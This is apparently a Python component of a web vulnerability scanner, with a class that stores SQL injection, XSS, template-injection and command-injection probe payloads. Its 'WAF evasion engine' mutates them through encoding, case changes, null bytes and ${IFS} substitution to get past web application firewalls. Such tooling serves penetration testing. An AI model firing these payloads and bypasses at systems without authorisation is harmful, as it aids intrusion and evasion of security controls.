import urllib.parse
import base64
import random
import string

class PayloadEngine:
    def __init__(self, waf_detected=False):
        self.waf_detected = waf_detected
        self.payloads = {
            "sqli": [
                "' OR 1=1 --",
                "' OR '1'='1",
                "admin' --",
                "' UNION SELECT 1,2,3 --",
                "1' ORDER BY 10 --"
            ],
            "xss": [
                "<script>alert(1)</script>",
                "<img src=x onerror=alert(1)>",
                "javascript:alert(1)",
                "\"><script>alert(1)</script>"
            ],
            "ssti": [
                "{{7*7}}",
                "${7*7}",
                "<%= 7*7 %>",
                "{{config}}",
                "{{self}}"
            ],
            "cmdi": [
                "; whoami",
                "| whoami",
                "`whoami`",
                "$(whoami)",
                "& whoami"
            ]
        }

    def get_payloads(self, vuln_type):
        base_payloads = self.payloads.get(vuln_type, [])
        
        # If no WAF was detected, return standard payloads
        if not self.waf_detected:
            return base_payloads
            
        # WAF EVASION ENGINE
        evasion_payloads = []
        for p in base_payloads:
            evasion_payloads.append(p)
            
            # 1. URL Encoding Bypass
            evasion_payloads.append(urllib.parse.quote(p))
            
            # 2. Double URL Encoding (often bypasses Imperva/AWS)
            evasion_payloads.append(urllib.parse.quote(urllib.parse.quote(p)))
            
            # 3. SQLi specific bypasses (Comment injection / Whitespace mutation)
            if vuln_type == "sqli":
                evasion_payloads.append(p.replace(" ", "/**/"))
                evasion_payloads.append(p.replace(" ", "%0A"))
                
            # 4. XSS specific bypasses (Case mutation / tag disruption)
            if vuln_type == "xss":
                evasion_payloads.append(p.replace("script", "sCrIpT").replace("onerror", "oNeRrOr"))
                # Null byte injection
                evasion_payloads.append(p.replace("<script", "<scri%00pt"))
                
            # 5. CMDi specific bypasses (Space substitution)
            if vuln_type == "cmdi":
                evasion_payloads.append(p.replace(" ", "${IFS}"))
                evasion_payloads.append(p.replace("whoami", "who$@ami"))
        
        # Return base payloads + all mutated variations
        return list(set(evasion_payloads))

    def encode_payload(self, payload, encoding="url"):
        if encoding == "url":
            return urllib.parse.quote(payload)
        elif encoding == "base64":
            return base64.b64encode(payload.encode()).decode()
        elif encoding == "hex":
            return payload.encode().hex()
        return payload

    def generate_canary(self, length=8):
        return ''.join(random.choices(string.ascii_letters + string.digits, k=length))
